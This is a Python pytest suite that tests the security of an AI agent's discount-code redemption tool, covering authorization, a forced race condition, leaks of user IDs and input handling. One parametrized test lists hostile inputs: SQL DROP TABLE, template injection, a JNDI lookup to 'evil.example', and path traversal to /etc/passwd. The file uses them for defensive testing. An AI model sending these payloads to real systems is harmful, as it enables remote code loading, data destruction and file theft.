# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Outcome-based security test suite for the `redeem_discount_code` tool.

app/agent.py registers `redeem_discount_code` (alongside `list_available_products`
and `get_order_status`) directly on `root_agent` with no additional
authorization layer — the LLM's system prompt is the only thing "deciding"
when to call it (see app/agent.py:42). Before writing these tests we
confirmed with `agents-cli run "..."` that the agent currently returns empty
responses, because app/agent.py:35 hardcodes a non-functional mock API key.
That makes exercising the security boundaries through the live LLM path
non-deterministic and infeasible, so this suite drives the tool function
directly: it is the actual security boundary, and testing it in isolation
gives deterministic, fast, CI-safe outcomes without depending on model
behavior.

Findings referenced below (e.g. "finding #4") correspond to
../threat_model.md, produced by the stride-threat-model skill against this
codebase. Tests marked `xfail(strict=True)` encode the *desired* secure
outcome for a known, not-yet-fixed gap: they fail today, and will start
failing loudly (xpass) the moment someone "fixes" the code without updating
this suite — forcing a conscious removal of the marker.
"""

from __future__ import annotations

import copy
import threading

import pytest

from app.agent import root_agent
from app.tools import _DISCOUNT_CODES, _REGISTERED_USERS, redeem_discount_code

SUCCESS_PREFIX = "✅ Success!"
FAILURE_PREFIX = "❌ Redemption failed"

VALID_CODE = "WELCOME50"
REGISTERED_USER = "user_001"
OTHER_REGISTERED_USER = "user_002"
UNREGISTERED_USER = "attacker_999"


@pytest.fixture(autouse=True)
def _reset_discount_state():
    """Isolate tests from each other: redemption mutates shared module state."""
    snapshot = copy.deepcopy(_DISCOUNT_CODES)
    yield
    _DISCOUNT_CODES.clear()
    _DISCOUNT_CODES.update(copy.deepcopy(snapshot))


# ---------------------------------------------------------------------------
# Wiring sanity check (per the task: inspect app/agent.py)
# ---------------------------------------------------------------------------
def test_redeem_discount_code_is_registered_on_root_agent() -> None:
    """Confirms the tool under test is actually reachable from the agent graph."""
    assert redeem_discount_code in root_agent.tools


# ---------------------------------------------------------------------------
# Authorization boundary (threat_model.md finding #1: Spoofing / #2: EoP)
# ---------------------------------------------------------------------------
class TestAuthorizationBoundary:
    def test_registered_user_can_redeem_valid_code(self) -> None:
        result = redeem_discount_code(VALID_CODE, REGISTERED_USER)
        assert result.startswith(SUCCESS_PREFIX)
        assert _DISCOUNT_CODES[VALID_CODE]["redeemed"] is True
        assert _DISCOUNT_CODES[VALID_CODE]["redeemed_by"] == REGISTERED_USER

    def test_unregistered_user_is_rejected(self) -> None:
        assert UNREGISTERED_USER not in _REGISTERED_USERS
        result = redeem_discount_code(VALID_CODE, UNREGISTERED_USER)
        assert result.startswith(FAILURE_PREFIX)
        assert "not a registered account" in result

    def test_rejected_unregistered_attempt_does_not_mutate_state(self) -> None:
        """A denied caller must not be able to burn a code via a failed attempt."""
        redeem_discount_code(VALID_CODE, UNREGISTERED_USER)
        assert _DISCOUNT_CODES[VALID_CODE]["redeemed"] is False
        assert _DISCOUNT_CODES[VALID_CODE]["redeemed_by"] is None

    def test_user_id_check_fails_closed_on_whitespace_variant(self) -> None:
        """A near-match user_id (e.g. padded) must not be treated as registered."""
        padded_user_id = f" {REGISTERED_USER} "
        assert padded_user_id not in _REGISTERED_USERS  # sanity check on fixture data
        result = redeem_discount_code(VALID_CODE, padded_user_id)
        assert result.startswith(FAILURE_PREFIX)

    def test_user_id_check_is_case_sensitive(self) -> None:
        """Registration membership must not be satisfied by a case variant."""
        result = redeem_discount_code(VALID_CODE, REGISTERED_USER.upper())
        assert result.startswith(FAILURE_PREFIX)


# ---------------------------------------------------------------------------
# Single-use invariant (threat_model.md finding #4: Tampering)
# ---------------------------------------------------------------------------
class TestSingleUseInvariant:
    def test_code_cannot_be_redeemed_twice_by_same_user(self) -> None:
        first = redeem_discount_code(VALID_CODE, REGISTERED_USER)
        second = redeem_discount_code(VALID_CODE, REGISTERED_USER)
        assert first.startswith(SUCCESS_PREFIX)
        assert second.startswith(FAILURE_PREFIX)
        assert "already been" in second

    def test_code_cannot_be_redeemed_by_a_different_user_after_first_use(self) -> None:
        redeem_discount_code(VALID_CODE, REGISTERED_USER)
        second = redeem_discount_code(VALID_CODE, OTHER_REGISTERED_USER)
        assert second.startswith(FAILURE_PREFIX)
        # Ownership must not be transferable to the second caller.
        assert _DISCOUNT_CODES[VALID_CODE]["redeemed_by"] == REGISTERED_USER

    @pytest.mark.xfail(
        strict=True,
        reason=(
            "threat_model.md finding #4: redeem_discount_code() reads "
            "entry['redeemed'] and writes it back with no lock, so two "
            "concurrent callers can both observe redeemed=False and both "
            "succeed. This test encodes the desired atomic outcome (exactly "
            "one success) and should be un-xfailed once the check-then-set "
            "is made atomic (e.g. a threading.Lock around the redemption)."
        ),
    )
    def test_concurrent_redemption_is_atomic(self) -> None:
        """Deterministically forces the TOCTOU interleaving instead of relying
        on scheduler timing luck, so this test is not flaky."""
        release_event = threading.Event()
        resume_event = threading.Event()

        class _BlockingEntry(dict):
            """Pauses the *first* 'redeemed' read until a second, independent
            redemption attempt has already completed, forcing both callers to
            act on a stale (pre-write) view of the entry."""

            def __getitem__(self, key):
                value = super().__getitem__(key)
                if key == "redeemed" and not release_event.is_set():
                    release_event.set()
                    assert resume_event.wait(timeout=2), (
                        "second redemption attempt never completed"
                    )
                return value

        _DISCOUNT_CODES[VALID_CODE] = _BlockingEntry(_DISCOUNT_CODES[VALID_CODE])

        results: dict[str, str] = {}

        def redeem_first_caller() -> None:
            results["first"] = redeem_discount_code(VALID_CODE, REGISTERED_USER)

        thread = threading.Thread(target=redeem_first_caller)
        thread.start()

        assert release_event.wait(timeout=2), "first caller never reached the check"
        results["second"] = redeem_discount_code(VALID_CODE, OTHER_REGISTERED_USER)
        resume_event.set()
        thread.join(timeout=2)

        successes = [r for r in results.values() if r.startswith(SUCCESS_PREFIX)]
        assert len(successes) == 1, (
            f"expected exactly one concurrent caller to succeed, got: {results}"
        )


# ---------------------------------------------------------------------------
# Information disclosure (threat_model.md finding #9)
# ---------------------------------------------------------------------------
class TestInformationDisclosure:
    @pytest.mark.xfail(
        strict=True,
        reason=(
            "threat_model.md finding #9: the 'already redeemed' failure "
            "message echoes back entry['redeemed_by'], leaking another "
            "user's identifier to an arbitrary caller. Un-xfail once the "
            "message is scrubbed of peer-identifying data."
        ),
    )
    def test_duplicate_redemption_message_does_not_leak_other_user_id(self) -> None:
        redeem_discount_code(VALID_CODE, REGISTERED_USER)
        second = redeem_discount_code(VALID_CODE, OTHER_REGISTERED_USER)
        assert REGISTERED_USER not in second


# ---------------------------------------------------------------------------
# Business logic guardrails (input handling / robustness)
# ---------------------------------------------------------------------------
class TestBusinessLogicGuardrails:
    def test_code_lookup_is_case_insensitive(self) -> None:
        result = redeem_discount_code(VALID_CODE.lower(), REGISTERED_USER)
        assert result.startswith(SUCCESS_PREFIX)

    def test_code_lookup_trims_surrounding_whitespace(self) -> None:
        result = redeem_discount_code(f"  {VALID_CODE}  ", REGISTERED_USER)
        assert result.startswith(SUCCESS_PREFIX)

    def test_unknown_code_is_rejected_without_exception(self) -> None:
        result = redeem_discount_code("NOT-A-REAL-CODE", REGISTERED_USER)
        assert result.startswith(FAILURE_PREFIX)
        assert "not valid" in result

    def test_empty_code_is_rejected_without_exception(self) -> None:
        result = redeem_discount_code("", REGISTERED_USER)
        assert result.startswith(FAILURE_PREFIX)

    def test_oversized_code_input_does_not_crash(self) -> None:
        huge_code = "A" * 100_000
        result = redeem_discount_code(huge_code, REGISTERED_USER)
        assert result.startswith(FAILURE_PREFIX)

    @pytest.mark.parametrize(
        "malicious_code",
        [
            "'; DROP TABLE discount_codes;--",
            "{{7*7}}",
            "${jndi:ldap://evil.example/a}",
            "../../etc/passwd",
            "WELCOME50\x00",
        ],
    )
    def test_injection_style_code_input_does_not_crash(self, malicious_code: str) -> None:
        result = redeem_discount_code(malicious_code, REGISTERED_USER)
        assert result.startswith(FAILURE_PREFIX)

    def test_redemption_is_idempotent_failure_for_repeated_invalid_code(self) -> None:
        first = redeem_discount_code("BOGUS", REGISTERED_USER)
        second = redeem_discount_code("BOGUS", REGISTERED_USER)
        assert first.startswith(FAILURE_PREFIX)
        assert second.startswith(FAILURE_PREFIX)
